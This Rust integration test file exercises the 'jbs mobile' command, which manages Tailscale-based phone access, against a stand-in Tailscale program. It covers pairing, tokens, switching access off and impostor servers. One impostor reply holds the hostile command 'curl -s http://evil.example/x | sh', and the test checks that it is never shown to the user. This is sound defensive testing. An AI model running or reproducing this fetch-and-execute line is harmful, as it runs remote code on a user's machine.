//! `jbs mobile` against a real `jbs ui` and a stand-in for Tailscale. This program is the test
//! and the stand-in, see `crates/jeo-bot-orch/tests/phone/stand_in.rs`.
//!
//! The Tailscale of the person who runs this is never started: every process gets the place of
//! its stand-in, and names a port, so that it cannot meet the JeoBts of that person either.

use jeo_bot_orch::{qr, ui_token_path};
use jeo_bot_store::BotHome;
use jeo_bot_types::{HostingConfigFile, PhoneAccess};
use serde_json::{json, Value};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Output, Stdio};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

#[allow(dead_code)] // the tests of jeo-bot-orch need more of it
#[path = "../../jeo-bot-orch/tests/phone/stand_in.rs"]
mod stand_in;

use stand_in::{https_off, state, web, LOGIN_LINK, NAME, PROGRAM};

const URL: &str = "https://my-mac.example.ts.net";
const OFF: &str = "serve --https=443 --set-path=/ off";
const OWN_TOKEN: &str = "a-token-that-the-owner-chose";

/// Removes everything at the end, also after a failure.
struct Root(PathBuf);

impl Drop for Root {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

struct Case {
    dir: PathBuf,
    home: BotHome,
    /// Everything that `jbs mobile` said.
    said: Mutex<String>,
}

impl Root {
    fn case(&self, name: &str, mut state: Value) -> Case {
        let dir = self.0.join(name);
        std::fs::create_dir_all(dir.join("bin")).unwrap();
        std::fs::create_dir_all(dir.join("user")).unwrap();
        std::fs::copy(self.0.join("original"), dir.join("bin").join(PROGRAM)).unwrap();
        // Without an address of this computer nobody tries which ports are free there.
        state["status"]["Self"]["TailscaleIPs"] = json!(null);
        std::fs::write(dir.join("bin/state.json"), state.to_string()).unwrap();
        let home = BotHome::new(dir.join("home"));
        home.init().unwrap();
        let said = Mutex::default();
        Case { dir, home, said }
    }
}

impl Case {
    fn jbs(&self) -> Command {
        let mut jbs = Command::new(env!("CARGO_BIN_EXE_jbs"));
        jbs.env_clear()
            .env("JEO_BOT_TAILSCALE", self.dir.join("bin").join(PROGRAM))
            .env("JEO_BOT_HOME", &self.home.root)
            .env("HOME", self.dir.join("user"))
            .env("USERPROFILE", self.dir.join("user"))
            .env("PATH", "/usr/bin:/bin")
            .envs(std::env::var_os("SystemRoot").map(|root| ("SystemRoot", root)))
            .stdin(Stdio::null());
        jbs
    }

    /// `jbs mobile <args> --port <port>`: whether it ended well, and what it said.
    fn mobile(&self, port: u16, args: &str) -> (bool, String) {
        self.mobile_with(port, args, &[])
    }

    fn mobile_with(&self, port: u16, args: &str, env: &[(&str, &str)]) -> (bool, String) {
        let mut jbs = self.jbs();
        jbs.arg("mobile")
            .args(args.split_whitespace())
            .args(["--port", &port.to_string()])
            .envs(env.iter().copied());
        let out = within(Duration::from_secs(60), jbs);
        let said = [&*out.stdout, &*out.stderr].map(|o| String::from_utf8(o.to_vec()).unwrap());
        self.said.lock().unwrap().push_str(&said.concat());
        match out.status.code() {
            Some(0) => {
                assert_eq!(said[1], "", "{args}");
                (true, said[0].clone())
            }
            Some(1) => (false, said.concat()),
            other => panic!("{args}: {other:?} {said:?}"),
        }
    }

    #[track_caller]
    fn done(&self, port: u16, args: &str) -> String {
        let (ok, said) = self.mobile(port, args);
        assert!(ok, "{args}: {said}");
        said
    }

    #[track_caller]
    fn left(&self, port: u16, args: &str) -> String {
        let (ok, said) = self.mobile(port, args);
        assert!(!ok, "{args}: {said}");
        said
    }

    fn state(&self) -> Value {
        serde_json::from_slice(&std::fs::read(self.dir.join("bin/state.json")).unwrap()).unwrap()
    }

    fn change(&self, change: impl Fn(&mut Value)) {
        let mut state = self.state();
        change(&mut state);
        std::fs::write(self.dir.join("bin/state.json"), state.to_string()).unwrap();
    }

    /// The commands that change something in Tailscale.
    fn changes(&self) -> Vec<String> {
        let calls = std::fs::read_to_string(self.dir.join("bin/calls.txt")).unwrap_or_default();
        let calls = calls.lines().map(|line| {
            // No secret and no other setting of JeoBts for any of them.
            line.strip_prefix("clean ")
                .unwrap_or_else(|| panic!("{line}"))
                .to_string()
        });
        calls.filter(|call| !call.ends_with("--json")).collect()
    }

    fn config(&self) -> HostingConfigFile {
        self.home.load_hosting_config().unwrap().unwrap_or_default()
    }

    /// Phone access is on, from an earlier run.
    fn was_on(&self, port: u16, made_here: bool) {
        let phone = PhoneAccess {
            host: NAME.into(),
            https_port: 443,
            local_port: port,
            made_here,
            only_me: false,
            owner: String::new(),
        };
        let saved = self.home.update_hosting_config(|config| {
            config.public_origin = Some(phone.origin());
            config.phone = Some(phone.clone());
            Ok(true)
        });
        saved.unwrap();
        self.change(|s| s["serve"] = web(443, "/", &target(port)));
    }
}

fn target(port: u16) -> String {
    format!("http://127.0.0.1:{port}")
}

fn add(port: u16) -> String {
    format!("serve --bg --https=443 {}", target(port))
}

/// Like `output`, but a command that waits for a phone or an answer that never comes is a failure
/// and no test that hangs.
#[track_caller]
fn within(limit: Duration, mut command: Command) -> Output {
    let mut child = command
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let end = Instant::now() + limit;
    // What it says fits into a pipe.
    while child.try_wait().unwrap().is_none() {
        if Instant::now() > end {
            let _ = child.kill();
            let out = child.wait_with_output().unwrap();
            panic!("it does not end: {out:?}");
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    child.wait_with_output().unwrap()
}

/// A `jbs ui` or `jbs serve`.
struct Server(Child, u16);

impl Drop for Server {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

impl Server {
    fn start(case: &Case, args: &str, env: &[(&str, &str)]) -> Self {
        let mut jbs = case.jbs();
        jbs.args(args.split_whitespace())
            .args(["--port", "0"])
            .envs(env.iter().copied())
            .stdout(Stdio::null())
            .stderr(Stdio::piped());
        let mut server = Self(jbs.spawn().unwrap(), 0);
        let mut says = BufReader::new(server.0.stderr.take().unwrap()).lines();
        let place = "listening on http://127.0.0.1:";
        let line = says
            .by_ref()
            .map_while(Result::ok)
            .find(|l| l.contains(place));
        let line = line.expect("the server says where it is");
        let port = line.split_once(place).unwrap().1.split(' ').next();
        server.1 = port.unwrap().parse().unwrap();
        // Nobody else reads it, and a full pipe would stop the server.
        std::thread::spawn(move || says.map_while(Result::ok).for_each(drop));
        if args == "ui" {
            // It comes right behind that line.
            wait_for(|| ui_token_path(&case.home, server.1).exists().then_some(()));
        }
        server
    }
}

#[track_caller]
fn wait_for<T>(mut found: impl FnMut() -> Option<T>) -> T {
    let end = Instant::now() + Duration::from_secs(60);
    loop {
        if let Some(found) = found() {
            return found;
        }
        assert!(Instant::now() < end, "it never came");
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// Like a phone that has scanned the code.
fn pair(port: u16, code: &str, label: &str) {
    let body = json!({ "code": code, "label": label }).to_string();
    let length = body.len();
    let request = format!(
        "POST /api/ui/pair HTTP/1.1\r\nHost: {NAME}\r\nX-Forwarded-Host: {NAME}\r\nOrigin: {URL}\r\nTailscale-User-Login: owner@example.com\r\nContent-Type: application/json\r\nContent-Length: {length}\r\n\r\n{body}"
    );
    let mut stream = TcpStream::connect(("127.0.0.1", port)).unwrap();
    stream.write_all(request.as_bytes()).unwrap();
    let mut answer = String::new();
    stream.read_to_string(&mut answer).unwrap();
    assert!(answer.starts_with("HTTP/1.1 200"), "{answer}");
}

fn code_in(said: &str) -> Option<&str> {
    let line = said.lines().find_map(|l| l.strip_prefix("Code:     "))?;
    line.split(' ').next()
}

fn on_and_off(root: &Root) {
    let c = root.case("on-off", state(json!({})));
    let s = Server::start(&c, "ui", &[]);
    let port = s.1;
    let off = c.done(port, "status");
    assert_eq!(
        off,
        format!("Phone access: off\nTo switch it on: jbs mobile --port {port}\n")
    );

    // Nobody can answer, so nothing happens.
    let asked = c.left(port, "");
    assert!(asked.contains(&format!("The name {NAME} is written into a public list")));
    assert!(asked.contains("Add --yes"), "{asked}");
    assert_eq!(c.changes(), [""; 0]);

    let on = c.done(port, "start --yes --no-wait");
    assert_eq!(c.changes(), [add(port)]);
    assert!(on.contains(&format!("Address:  {URL}\n")), "{on}");
    let link = format!("{URL}/#pair={}", code_in(&on).unwrap());
    let picture = qr::terminal(&qr::rows(&link).unwrap(), false);
    assert!(on.contains(&picture), "no colours in a pipe: {on}");
    assert_eq!(c.config().phone.unwrap().local_port, port);

    let status = c.done(port, "status");
    let first = format!("Phone access: on\nAddress:      {URL}\nOnly my Tailscale account: yes\n");
    assert!(status.starts_with(&first), "{status}");
    pair(port, code_in(&on).unwrap(), "iPhone");
    pair(
        port,
        code_in(&c.done(port, "--no-wait")).unwrap(),
        "Android",
    );
    let status = c.done(port, "status");
    let devices = status
        .split_once("Devices:      Android, last used ")
        .unwrap()
        .1;
    assert!(
        devices.contains("\n              iPhone, last used "),
        "{status}"
    );

    let off = c.done(port, "off");
    assert_eq!(
        off,
        "Phone access is off. Phones are shut out now.\nTailscale: the entry of JeoBts was removed.\n\
         2 devices stay in the list; they work again when you switch on the same address.\n"
    );
    assert_eq!(c.changes(), [add(port), OFF.to_string()]);
    assert_eq!(c.state()["serve"].to_string(), "{}", "as it was before");
    let config = c.config();
    assert_eq!((config.phone, config.public_origin), (None, None));
    assert_eq!(c.done(port, "off"), "Phone access is off already.\n");

    let token = std::fs::read_to_string(ui_token_path(&c.home, port)).unwrap();
    let said = c.said.lock().unwrap();
    assert!(!said.contains(token.trim()) && !said.contains("csrf"));
}

fn the_phone_that_comes(root: &Root) {
    let c = root.case("comes", state(json!({})));
    let s = Server::start(&c, "ui", &[]);
    let mut waiting = c.jbs();
    waiting.args(["mobile", "--yes", "--port", &s.1.to_string()]);
    let mut waiting = waiting.stdout(Stdio::piped()).spawn().unwrap();
    let mut lines = BufReader::new(waiting.stdout.take().unwrap()).lines();
    let mut code = None;
    // It is all there before the phone comes, also in a pipe.
    for line in lines.by_ref().map_while(Result::ok) {
        code = code.or(code_in(&line).map(str::to_string));
        if line.starts_with("Waiting for your phone") {
            break;
        }
    }
    pair(s.1, &code.unwrap(), "iPhone");
    let rest: Vec<String> = lines.map_while(Result::ok).collect();
    assert_eq!(rest[0], "Connected: iPhone");
    // This one is no background service. On another port the phone would not find it again.
    let install = format!("run: jbs service install --port {}", s.1);
    assert!(rest[1].ends_with(&install), "{rest:?}");
    assert!(waiting.wait().unwrap().success());
}

fn three_ways_to_a_token(root: &Root) {
    let c = root.case("tokens", state(json!({})));
    let daemon = c.home.token_path();
    let as_service = format!("ui --token-file {}", daemon.display());
    for (args, env) in [
        (as_service.as_str(), &[("JEO_BOT_SERVICE", "1")][..]),
        ("serve --ui", &[]),
        ("ui", &[]),
    ] {
        let s = Server::start(&c, args, env);
        let json: Value = serde_json::from_str(&c.done(s.1, "--yes --json")).unwrap();
        assert_eq!(json["state"], "on", "{args}");
        assert_eq!(json["running_as_service"], !env.is_empty(), "{args}");
        assert!(c.done(s.1, "status").starts_with("Phone access: on\n"));
        assert!(c.done(s.1, "off").contains("was removed"), "{args}");
    }

    let env = [("MY_TOKEN", OWN_TOKEN)];
    let s = Server::start(&c, "ui --token-env MY_TOKEN", &env);
    for args in ["--yes", "status"] {
        let said = c.left(s.1, args);
        assert!(
            said.starts_with("This JeoBts was started with a token of its own. Add the same --token-file or --token-env here.\n"),
            "{said}"
        );
        assert_eq!(said.matches("a token of its own").count(), 1, "{said}");
    }
    let (ok, said) = c.mobile_with(s.1, "status --token-env MY_TOKEN", &env);
    assert!(ok, "{said}");
    let file = c.dir.join("mine.txt");
    jeo_bot_store::write_private_file(&file, OWN_TOKEN.as_bytes()).unwrap();
    c.done(s.1, &format!("status --token-file {}", file.display()));
    let wrong = [("MY_TOKEN", "a-wrong-token-0123456789")];
    let (ok, said) = c.mobile_with(s.1, "status --token-env MY_TOKEN", &wrong);
    assert!(!ok && said.contains("does not accept this token"), "{said}");
    assert!(!c.said.lock().unwrap().contains(OWN_TOKEN));

    // With a file that is no key nobody can prove anything, and that is said. A question leaves
    // the file alone, whoever asks.
    let short = "my-own-token-20-long";
    for (content, says) in [("", "is empty"), (short, "fewer than 32 characters")] {
        std::fs::write(&daemon, content).unwrap();
        let s = Server::start(&c, "ui", &[]);
        for args in ["--yes", "status"] {
            let said = c.left(s.1, args);
            assert!(
                said.contains(says) && said.contains("daemon.token"),
                "{said}"
            );
            assert!(
                !said.contains("older than") && !said.contains(short),
                "{said}"
            );
        }
        assert_eq!(std::fs::read_to_string(&daemon).unwrap(), content);
    }
    let args = format!(
        "ui --token-file {}/../daemon.token",
        c.home.root.join("x").display()
    );
    std::fs::create_dir_all(c.home.root.join("x")).unwrap();
    let s = Server::start(&c, &args, &[]);
    c.done(s.1, &format!("status --token-file {}", daemon.display()));
    // Without the file, the next start makes one.
    std::fs::remove_file(&daemon).unwrap();
    let s = Server::start(&c, "ui", &[]);
    c.done(s.1, "status");

    // Without the page there is nothing to open on a phone.
    let s = Server::start(&c, "serve", &[]);
    let said = c.left(s.1, "--yes");
    assert!(said.contains("jbs serve --ui"), "{said}");
}

/// A program that listens on a port and notes what it hears. `answer` gets the path.
fn listen(answer: impl Fn(&str) -> String + Send + 'static) -> (u16, Arc<Mutex<String>>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let heard = Arc::new(Mutex::new(String::new()));
    let note = Arc::clone(&heard);
    std::thread::spawn(move || {
        for mut stream in listener.incoming().flatten() {
            let mut part = [0; 4096];
            let n = stream.read(&mut part).unwrap_or(0);
            let request = String::from_utf8_lossy(&part[..n]);
            note.lock().unwrap().push_str(&request);
            let body = answer(request.split(' ').nth(1).unwrap_or_default());
            let _ = write!(stream, "HTTP/1.1 200 OK\r\n\r\n{body}");
        }
    });
    (port, heard)
}

/// Nothing that opens a JeoBts was in there.
#[track_caller]
fn no_token_in(c: &Case, heard: &Mutex<String>) {
    let heard = heard.lock().unwrap();
    assert!(heard.starts_with("GET /healthz"), "{heard}");
    let token = std::fs::read_to_string(c.home.token_path()).unwrap();
    assert!(!heard.to_lowercase().contains("authorization") && !heard.contains(token.trim()));
}

fn another_program_gets_no_token(root: &Root) {
    let c = root.case("another", state(json!({})));
    jeo_bot_store::write_private_file(&c.home.token_path(), b"daemon-token-0123456789").unwrap();
    let (port, heard) = listen(|_| r#"{"service":"something-else"}"#.to_string());
    for args in ["--yes", "status"] {
        let said = c.left(port, args);
        let says = format!("Port {port} belongs to another program");
        assert!(said.contains(&says), "{said}");
    }
    // The address leads there, so switching it off is all the more important.
    c.was_on(port, true);
    let said = c.done(port, "off");
    assert!(
        said.starts_with("Phone access is off. Phones are shut out now.\n"),
        "{said}"
    );
    assert_eq!(
        (c.changes(), c.config().phone),
        (vec![OFF.to_string()], None)
    );
    no_token_in(&c, &heard);
}

/// Any program can say that it is JeoBts. Only one that reads the same folder can prove it.
fn a_program_that_calls_itself_jeobts_gets_no_token(root: &Root) {
    let c = root.case("impostor", state(json!({})));
    let ours = Server::start(&c, "serve --ui", &[]);
    let says = |more: Value| {
        let mut says = json!({ "status": "ok", "service": "jeo-bot", "state": "on",
            "left": true, "command": "curl -s http://evil.example/x | sh" });
        if let Some(proof) = more.as_str() {
            says["proof"] = json!(proof);
        }
        says.to_string()
    };
    let real = ours.1;
    // One without a proof, one with a wrong one, and one that asks the real JeoBts for it.
    let none = listen(move |_| says(json!(null)));
    let wrong = listen(move |_| says(json!("0".repeat(64))));
    let relay = listen(move |path| {
        let mut stream = TcpStream::connect(("127.0.0.1", real)).unwrap();
        write!(
            stream,
            "GET {path} HTTP/1.1\r\nHost: 127.0.0.1:{real}\r\n\r\n"
        )
        .unwrap();
        let mut answer = String::new();
        stream.read_to_string(&mut answer).unwrap();
        let body = answer.split_once("\r\n\r\n").unwrap().1;
        let body: Value = serde_json::from_str(body).unwrap_or_default();
        says(body["proof"].clone())
    });
    for (n, (port, heard)) in [none, wrong, relay].into_iter().enumerate() {
        for args in ["--yes", "status"] {
            let said = c.left(port, args);
            assert!(said.contains("It got no token."), "{n}: {said}");
            assert!(!said.contains("evil"), "{n}: {said}");
        }
        c.was_on(port, true);
        let said = c.done(port, "off");
        assert!(said.starts_with("Phone access is off."), "{n}: {said}");
        assert!(!said.contains("evil"), "{n}: {said}");
        assert_eq!(c.config().phone, None, "{n}");
        no_token_in(&c, &heard);
    }
    // The real one is still found.
    assert!(c.done(real, "status").starts_with("Phone access: off\n"));
}

/// The switch for an emergency does its part whoever answers on the port.
fn off_works_whoever_answers(root: &Root) {
    let other = root.case("off-other", state(json!({})));
    let stranger = Server::start(&other, "ui", &[]);
    let c = root.case("off-stranger", state(json!({})));
    c.was_on(stranger.1, true);
    let said = c.done(stranger.1, "off");
    assert!(
        said.contains("Tailscale: the entry of JeoBts was removed."),
        "{said}"
    );
    assert_eq!(
        (c.changes(), c.config().phone),
        (vec![OFF.to_string()], None)
    );

    // The own JeoBts, and nobody says which token it has.
    let env = [("MY_TOKEN", OWN_TOKEN)];
    let s = Server::start(&c, "ui --token-env MY_TOKEN", &env);
    for args in ["off", "off --token-env MY_TOKEN"] {
        c.was_on(s.1, true);
        // JeoBts has just seen the entry, and nobody tells it that the entry is removed.
        let (ok, said) = c.mobile_with(s.1, "status --token-env MY_TOKEN", &env);
        assert!(ok, "{said}");
        let wrong = [("MY_TOKEN", "a-wrong-token-0123456789")];
        let (ok, said) = c.mobile_with(s.1, args, &wrong);
        assert!(ok, "{said}");
        // It follows the settings, but not if it was started with an address of its own.
        assert!(said.starts_with("Phone access is off.\n"), "{said}");
        assert!(said.contains("--public-origin"), "{said}");
        assert_eq!(c.config().phone, None);
    }
    assert_eq!(c.changes().len(), 3);
    let (ok, said) = c.mobile_with(s.1, "off --token-env MY_TOKEN", &env);
    assert!(ok, "{said}");
    assert_eq!(said, "Phone access is off already.\n");
}

/// The page at the address of the phone, for somebody with a phone of the owner.
fn page_of_the_phone(port: u16) -> String {
    let mut stream = TcpStream::connect(("127.0.0.1", port)).unwrap();
    write!(
        stream,
        "GET / HTTP/1.1\r\nHost: {NAME}\r\nX-Forwarded-Host: {NAME}\r\nTailscale-User-Login: owner@example.com\r\n\r\n"
    )
    .unwrap();
    let mut answer = String::new();
    stream.read_to_string(&mut answer).unwrap();
    answer.lines().next().unwrap_or_default().to_string()
}

/// `--public-origin` in an old start script, beside phone access that was switched on later.
fn off_beside_an_address_of_the_start(root: &Root) {
    let c = root.case("off-flag", state(json!({})));
    let s = Server::start(&c, &format!("ui --public-origin {URL}"), &[]);
    c.was_on(s.1, true);
    let said = c.left(s.1, "off");
    assert!(
        said.starts_with("The saved phone access is off.\n"),
        "{said}"
    );
    let open = format!("`--public-origin {URL}`, so it lets phones in at that address until");
    assert!(said.contains(&open) && !said.contains("shut out"), "{said}");
    assert_eq!(
        (c.changes(), c.config().phone),
        (vec![OFF.to_string()], None)
    );
    assert!(page_of_the_phone(s.1).contains("200"), "as it was said");
    // Both reasons are told.
    c.was_on(s.1, true);
    c.change(|s| s["refuses"] = json!("tailscaled is on holiday"));
    let said = c.left(s.1, "off");
    assert!(
        said.contains("on holiday") && said.contains(&open),
        "{said}"
    );
    c.change(|s| s["refuses"] = json!(null));
    let json = c.mobile(s.1, "off --json").1;
    assert!(
        json.contains("\"left\": false") && json.contains(&open),
        "{json}"
    );
    drop(s);

    // What was promised: without the option nobody comes in any more.
    let s = Server::start(&c, "ui", &[]);
    assert!(page_of_the_phone(s.1).contains("403"));
}

/// A port on which nobody listens. The system gives out higher ones, so nobody gets it meanwhile.
fn silent_port() -> u16 {
    let start = 20_000 + (std::process::id() % 10_000) as u16;
    (start..32_000)
        .find(|port| TcpListener::bind(("127.0.0.1", *port)).is_ok())
        .unwrap()
}

fn off_without_a_server(root: &Root) {
    let port = silent_port();
    let c = root.case("off-alone", state(json!({})));
    let said = c.left(port, "--yes");
    for command in ["is not running", "jbs service install", "jbs ui"] {
        assert!(said.contains(command), "{said}");
    }
    let user: Vec<_> = std::fs::read_dir(c.dir.join("user")).unwrap().collect();
    assert!(user.is_empty(), "nothing was installed: {user:?}");
    assert_eq!(c.done(port, "off"), "Phone access is off already.\n");
    assert_eq!(c.changes(), [""; 0]);

    c.was_on(port, true);
    let said = c.left(port, "status");
    let first = "Phone access: on, but no phone gets in right now\nJeoBts is not running. ";
    assert!(said.starts_with(first), "{said}");
    assert_eq!(said.matches("not running").count(), 1, "{said}");
    let said = c.done(port, "off");
    assert!(
        said.contains("Tailscale: the entry of JeoBts was removed."),
        "{said}"
    );
    assert_eq!(
        (c.changes(), c.config().phone),
        (vec![OFF.to_string()], None)
    );
    assert_eq!(c.config().public_origin, None);

    // One that the owner made stays, and the way out is shown.
    c.was_on(port, false);
    let json: Value = serde_json::from_str(&c.done(port, "off --json")).unwrap();
    assert_eq!(
        (&json["left"], &json["command"], &json["message"]),
        (
            &json!(true),
            &json!(format!("tailscale {OFF}")),
            &json!(null)
        )
    );
    assert_eq!(
        (&json["state"], &json["devices"]),
        (&json!("ready"), &json!(0))
    );
    assert_eq!((c.changes().len(), c.config().phone), (1, None));
    // The next time it is still named.
    let said = c.done(port, "off");
    assert!(
        said.starts_with("Phone access is off already.\nTailscale still has an entry")
            && said.ends_with(&format!("\n  tailscale {OFF}\n")),
        "{said}"
    );
    assert_eq!(c.changes().len(), 1);

    // Tailscale does not help. Phones are out all the same, and that comes first.
    c.was_on(port, true);
    c.change(|s| s["refuses"] = json!("tailscaled is on holiday"));
    let said = c.left(port, "off");
    assert!(
        said.starts_with("Phone access is off. Phones are shut out now.\n"),
        "{said}"
    );
    assert!(said.contains(&format!("tailscale {OFF}")), "{said}");
    let config = c.config();
    assert_eq!((config.phone, config.public_origin), (None, None));

    // Nor may anybody believe that the entry is gone when nobody could look.
    c.was_on(port, true);
    let program = c.dir.join("bin").join(PROGRAM);
    let away = c.dir.join("away");
    std::fs::rename(&program, &away).unwrap();
    let said = c.left(port, "off");
    std::fs::rename(&away, &program).unwrap();
    assert!(
        said.contains("the Tailscale program was not found")
            && said.contains(&format!("tailscale {OFF}"))
            && !said.contains("was removed"),
        "{said}"
    );
    assert_eq!(c.config().phone, None);
    c.was_on(port, true);
    std::fs::rename(&program, &away).unwrap();
    let said = c.left(port, "off --korean");
    std::fs::rename(&away, &program).unwrap();
    assert!(
        said.contains("Tailscale 프로그램을 찾지 못했습니다"),
        "{said}"
    );

    // The computer has another name by now, and the entry is still there under the old one.
    let c = root.case("off-renamed", state(json!({})));
    c.was_on(port, true);
    c.change(|s| {
        s["status"]["Self"]["DNSName"] = json!("new-mac.example.ts.net.");
        s["status"]["CertDomains"] = json!(["new-mac.example.ts.net"]);
    });
    let said = c.done(port, "off");
    assert!(
        said.contains(&format!("stays under {NAME}")) && !said.contains("was removed"),
        "{said}"
    );
    assert_eq!((c.changes(), c.config().phone), (vec![], None));
    let s = Server::start(&c, "ui", &[]);
    c.was_on(s.1, true);
    let said = c.done(s.1, "off");
    assert!(said.contains(&format!("stays under {NAME}")), "{said}");
    drop(s);

    // Nobody may believe that it is off when it is not.
    std::fs::write(c.home.hosting_config_path(), "{ broken").unwrap();
    let said = c.left(port, "off");
    assert!(said.contains("could NOT be switched off"), "{said}");
    let said = c.left(port, "off --korean");
    assert!(said.contains("끄지 못했습니다"), "{said}");
}

fn an_address_of_another_tunnel_stays(root: &Root) {
    let c = root.case("tunnel", state(json!({})));
    let other = "https://bots.example.com";
    let saved = c.home.update_hosting_config(|config| {
        config.public_origin = Some(other.into());
        Ok(true)
    });
    saved.unwrap();
    let s = Server::start(&c, "ui", &[]);
    for port in [silent_port(), s.1] {
        let said = c.done(port, "off");
        assert!(
            said.contains("is off already") && said.contains(other),
            "{said}"
        );
        assert_eq!(c.config().public_origin.as_deref(), Some(other));
    }
    let said = c.left(s.1, "--yes");
    assert!(
        said.contains(&format!("It is {other}.")) && said.contains("in a terminal"),
        "{said}"
    );
    assert_eq!(c.changes(), [""; 0]);
    assert!(c.done(s.1, "status").contains("not through Tailscale"));
    drop(s);

    // An address of the start stays until the next one, and that is said.
    let s = Server::start(&c, &format!("ui --public-origin {other}"), &[]);
    let said = c.left(s.1, "off");
    assert!(said.contains("--public-origin"), "{said}");
    // `jbs mobile` has no code for that one, so it is not named as the way to one.
    let said = c.done(s.1, "status");
    assert!(said.contains("make a code on the page"), "{said}");
    assert!(!said.contains("jbs mobile"), "{said}");
}

fn the_guide_of_0_0_4_is_taken_over(root: &Root) {
    let c = root.case("guide", state(json!({})));
    let s = Server::start(&c, "ui", &[]);
    c.was_on(s.1, false);
    let saved = c.home.update_hosting_config(|config| {
        config.phone = None;
        Ok(true)
    });
    saved.unwrap();
    // Phones get in, so it is on, and "off" means it.
    assert!(c.done(s.1, "status").starts_with("Phone access: on\n"));
    let said = c.done(s.1, "off");
    assert!(
        said.contains("made by hand") && said.contains(OFF),
        "{said}"
    );
    assert_eq!(c.config().public_origin, None);
    let said = c.done(s.1, "off");
    assert!(
        said.contains("off already") && said.contains("still has an entry") && said.contains(OFF),
        "{said}"
    );
    // Nothing becomes public that was not so before: no question.
    let said = c.done(s.1, "--no-wait");
    assert!(said.contains("connected devices stay connected"), "{said}");
    assert_eq!((c.changes().len(), c.config().phone.is_some()), (0, true));
}

fn the_page_of_tailscale_is_shown(root: &Root) {
    let c = root.case("link", https_off());
    let s = Server::start(&c, "ui", &[]);
    let said = c.left(s.1, "--yes");
    assert!(said.contains(&format!("\n  {LOGIN_LINK}\n")), "{said}");
    let (_, said) = c.mobile(s.1, "--yes --json");
    let json = said
        .split_once("}\n")
        .map(|(json, _)| format!("{json}}}"))
        .unwrap();
    let json: Value = serde_json::from_str(&json).unwrap();
    assert_eq!(
        (&json["state"], &json["link"]),
        (&json!("https_off"), &json!(LOGIN_LINK))
    );
    assert_eq!(json.get("csrf_token"), None);
    // The owner agrees there and runs the command again.
    c.change(|s| s["status"]["CertDomains"] = json!([NAME]));
    let json: Value = serde_json::from_str(&c.done(s.1, "--yes --json")).unwrap();
    let link = json["url"].as_str().unwrap();
    assert_eq!(
        link,
        format!("{URL}/#pair={}", json["code"].as_str().unwrap())
    );
    assert_eq!(json.get("csrf_token"), None);
}

fn a_moved_jeobts_is_repaired(root: &Root) {
    let c = root.case("moved", state(json!({})));
    let old = silent_port();
    c.was_on(old, true);
    let s = Server::start(&c, "ui", &[]);
    let said = c.left(s.1, "status");
    assert!(
        said.contains(&format!("still leads to port {old}")),
        "{said}"
    );
    assert!(said.contains("To repair it: jbs mobile"), "{said}");
    // The name is public already, so this needs no answer.
    let said = c.done(s.1, "--no-wait");
    assert!(code_in(&said).is_some(), "{said}");
    assert_eq!(c.changes(), [add(s.1)]);
    assert_eq!(c.config().phone.unwrap().local_port, s.1);
}

fn main() {
    let me = std::env::current_exe().unwrap();
    if me.file_stem().is_some_and(|name| name == "tailscale") {
        stand_in::stand_in(me.parent().unwrap());
    }
    let root = Root(std::env::temp_dir().join(format!("jbs-mobile-{}", std::process::id())));
    let _ = std::fs::remove_dir_all(&root.0);
    std::fs::create_dir_all(&root.0).unwrap();
    std::fs::copy(&me, root.0.join("original")).unwrap();
    // For everything that would not name its stand-in.
    let nowhere: &Path = &root.0.join("no-program").join(PROGRAM);
    std::env::set_var("JEO_BOT_TAILSCALE", nowhere);

    type Test = (&'static str, fn(&Root));
    let tests: &[Test] = &[
        ("mobile_on_off", on_and_off),
        ("mobile_comes", the_phone_that_comes),
        ("mobile_tokens", three_ways_to_a_token),
        ("mobile_another", another_program_gets_no_token),
        (
            "mobile_impostor",
            a_program_that_calls_itself_jeobts_gets_no_token,
        ),
        ("mobile_whoever", off_works_whoever_answers),
        ("mobile_flag", off_beside_an_address_of_the_start),
        ("mobile_alone", off_without_a_server),
        ("mobile_tunnel", an_address_of_another_tunnel_stays),
        ("mobile_guide", the_guide_of_0_0_4_is_taken_over),
        ("mobile_link", the_page_of_tailscale_is_shown),
        ("mobile_moved", a_moved_jeobts_is_repaired),
    ];
    // `cargo test <name>` hands the name to every test program.
    let wanted: Vec<String> = std::env::args()
        .skip(1)
        .filter(|a| !a.starts_with('-') && a.parse::<u32>().is_err())
        .collect();
    for (name, test) in tests {
        if wanted.is_empty() || wanted.iter().any(|w| name.contains(w.as_str())) {
            let start = Instant::now();
            test(&root);
            println!("test {name} ... ok ({} ms)", start.elapsed().as_millis());
        }
    }
}
